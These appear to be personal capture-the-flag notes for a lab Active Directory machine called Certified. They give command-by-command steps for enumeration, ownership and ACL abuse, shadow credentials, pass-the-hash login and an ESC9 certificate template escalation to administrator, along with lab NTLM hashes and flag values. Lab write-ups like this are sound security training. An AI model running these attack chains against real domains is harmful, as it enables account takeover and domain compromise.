# Enumeration

| Property              | Value         |
| --------------------- | ------------- |
| IP                    | 10.10.11.41   |
| OS family             | Windows       |
| Ports                 | DC ports      |
| Domain                | certified.htb |
| Hostname              | DC01          |
| Web server            |               |
| Web server language   |               |
| Web server frameworks |               |

## Foothold
Initial enumeration
- Interesting ports: SMB, LDAP
- Start with creds: `judith.mader`:`judith09`

SMB
- Some readable shares, but only default ones and no useful files

LDAP
- Interesting groups:
	- management -> contains `management_svc`, who is also in "Remote Management Users"
	- Cert Publishers -> contains `DC01`
- Interesting users:
	- `ca_operator` -> probably has something to do with the box since it's called "Certified"
	- `management_svc` -> can remote into the machine

BloodHound
- Our user has `WriteOwner` permissions over a group
- Path to ca_operator is found by BloodHound

Commands
```bash
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
# SMB
nxc smb $ip -u $user -p $pass --shares
enum4linux-ng -A -u $user -p $pass $ip  # Lots of info

# Enum LDAP users and groups
ldapsearch -x -H ldap://$ip -b 'dc=certified,dc=htb' -D "$user@$dom" -w $pass > ldapsearchdump.txt
ldapfieldenum ldapsearchdump.txt
nxc ldap $ip -u $user -p $pass --users
nxc ldap $ip -u $user -p $pass --groups
nxc ldap $ip -u $user -p $pass --groups | cut -d ' ' -f 44-48 | grep -v '\[' > groups.txt
while IFS= read -r grp; do echo "$grp ========="; nxc ldap -u $user -p $pass $ip --groups $grp; done < groups.txt

# Bloodhound
bloodhound-ce-python -d $dom -u $user -p $pass -dc $dom --zip -c All -ns $ip
bloodhound-cli containers up

# Vulnerable AD certificates
certipy-ad find -u "$user@$dom" -p $pass -dc-ip $ip -vulnerable -stdout  # No vulnerabilities found
certipy-ad find -u "$user@$dom" -p $pass -dc-ip $ip -stdout  # Finds user 'ca_operator' to have enrollment permissions for a certificate template

# BloodHound path from judith.mader to ca_operator
## WriteOwner over group "management"
impacket-owneredit -dc-ip $ip -action 'write' -new-owner $user -target Management $dom/$user:$pass  # Edit owner. Repeat to verify the edit was successful.
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal $user -target-dn 'CN=Management,CN=Users,DC=certified,DC=htb' $dom/$user:$pass  # Give us the permission to add members
net rpc group addmem "Management" $user -U $dom/$user%$pass -S $ip  # Add to group
nxc ldap $ip -u $user -p $pass --groups Management  # Verify group membership

## GenericWrite over user "management_svc"
sudo ntpdate $ip; ./targetedKerberoast.py -v -d $dom -u $user -p $pass  # Had to add ntpdate to overcome the "clock skew too great" error
john --wordlist=$ROCKYOU --format=krb5tgs management_svc_hash.txt  # Couldn't crack the hash with `john` though

## GenericWrite over user "management_svc" attempt 2 with PyWhisker (shadow credentials attack) -> didn't work with pywhisker though
uvx pywhisker -d $dom -u $user -p $pass --target management_svc --action "add"  # Obtain password 'pJ24UPQhTxAd08BjLq4w' and PFX certificate file
mv *.pfx cert.pfx
python3 gettgtpkinit.py $dom/$dchost'$' -cert-pfx cert.pfx -pfx-pass pJ24UPQhTxAd08BjLq4w out.ccache
## Retrying shadow credentials attack with `certipy-ad`
sudo ntpdate $ip; certipy-ad shadow auto -username $user@$dom -password $pass -account management_svc -target $dom -dc-ip $ip  # NTLM for management_svc: a091c1832bcdd4677c28b5a6a1295584
evil-winrm -i $ip -u management_svc -H a091c1832bcdd4677c28b5a6a1295584  # Shell!
```
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
| Hostname       |       |
Logged in as `management_svc`
- BloodHound said we have `GenericAll` over `ca_operator`

Commands
```bash
# GenericAll over ca_operator abuse -> another certipy shadow credentials attack
sudo ntpdate $ip; targetedKerberoast/targetedKerberoast.py -v -d $dom -u management_svc -H $ntlm  # Got krb5tgs hash, but can't crack it
sudo ntpdate $ip; certipy-ad shadow auto -username management_svc@$dom -hashes $ntlm -account ca_operator -target $dom -dc-ip $ip  # b4b86f45c6018f1b664f70805f45d8f2

# Retry discovery of vulnerable certificate templates
certipy-ad find -u "ca_operator@$dom" -hashes b4b86f45c6018f1b664f70805f45d8f2 -dc-ip $ip -vulnerable -stdout  # Found ESC9 vulnerability for CertifiedAuthentication

# ESC9 exploit
user1=management_svc
user2=ca_operator
user3=administrator
user1_ntlm=a091c1832bcdd4677c28b5a6a1295584
user2_ntlm=b4b86f45c6018f1b664f70805f45d8f2
# certipy-ad shadow auto -username "$user1@$dom" -p "$PASSWORD" -account user2  # Already done -> management_svc has GenericAll over ca_operator
certipy-ad account update -username "$user1@$dom" -hashes $user1_ntlm -user $user2 -upn $user3  # Change user2's UPN to $user3
certipy-ad req -username "$user2@$dom" -hashes $user2_ntlm -target DC01 -ca 'certified-DC01-CA' -template 'CertifiedAuthentication'  # Request certificate as $user2. Get certificate authority (CA) and template name from the vulnerable certificate info retrieved earlier
certipy-ad account update -username "$user1@$dom" -hashes $user1_ntlm -user $user2 -upn "$user2@$dom"  # Change $user2's UPN back
certipy-ad auth -pfx "$user3.pfx" -domain "$dom" -dc-ip $ip  # Authenticate using the certificate we obtained for $user3  # Got administrator hash
```
# Data
Users

| Username       | Password   | Hash | Email | Comments                                  |
| -------------- | ---------- | ---- | ----- | ----------------------------------------- |
| management_svc |            |      |       | NTLM = `a091c1832bcdd4677c28b5a6a1295584` |
| ca_operator    |            |      |       | NTLM = `b4b86f45c6018f1b664f70805f45d8f2` |
| judith.mader   | `judith09` |      |       |                                           |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 93726276dd7da545f272617be9a58152 |
| -------- | -------------------------------- |
| root.txt | a2edaa0cf409c004e011bad2193ff038 |
# Lessons learned
Misc
- TODO: Write `tldr` entry for `certipy`
- Use `certipy` as part of AD enum
- Tools used for the mentioned AD exploits
	- https://github.com/ShutdownRepo/targetedKerberoast
	- https://github.com/dirkjanm/PKINITtools
